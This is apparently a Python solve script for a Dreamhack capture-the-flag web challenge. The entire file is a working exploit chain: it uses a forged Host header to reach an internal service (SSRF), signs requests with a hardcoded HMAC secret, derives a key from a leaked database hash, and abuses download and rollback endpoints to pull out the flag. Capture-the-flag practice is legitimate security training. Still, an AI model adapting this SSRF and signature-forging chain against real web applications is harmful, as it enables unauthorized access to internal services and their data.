import hashlib
import hmac
import json
import requests

url= "http://host3.dreamhack.games:22652/"
s = requests.Session()

def sign(query):
    return hmac.new(b"let'sbitcorinparty", query.encode("ascii"), hashlib.sha512).hexdigest()

def ssrf(lang, extra={}):
    return s.get(f'{url}/apis/coin', headers={
        "Host": "private:5000",
        "Lang": lang,
        **extra
    })

# get current database hash
resp = ssrf("integrityStatus")

dbHash = json.loads(resp.headers["Lang"])["dbhash"]

key = hashlib.sha512(dbHash.encode("ascii")).hexdigest()

# create backup/integrityStatus
query = "src=http%3A%2F%2Flocalhost%3A5000%2FintegrityStatus"

resp = ssrf(f"download?{query}", {"Sign": sign(query)})

assert 'success' in resp.headers.get("Lang")

# trigger rollback
query = "dbhash=integrityStatus"

resp = ssrf(f"rollback?{query}", {
    "Sign": sign(query),
    "Key": key
})

flag = resp.headers.get("Lang", "").strip()
print("Flag:", flag)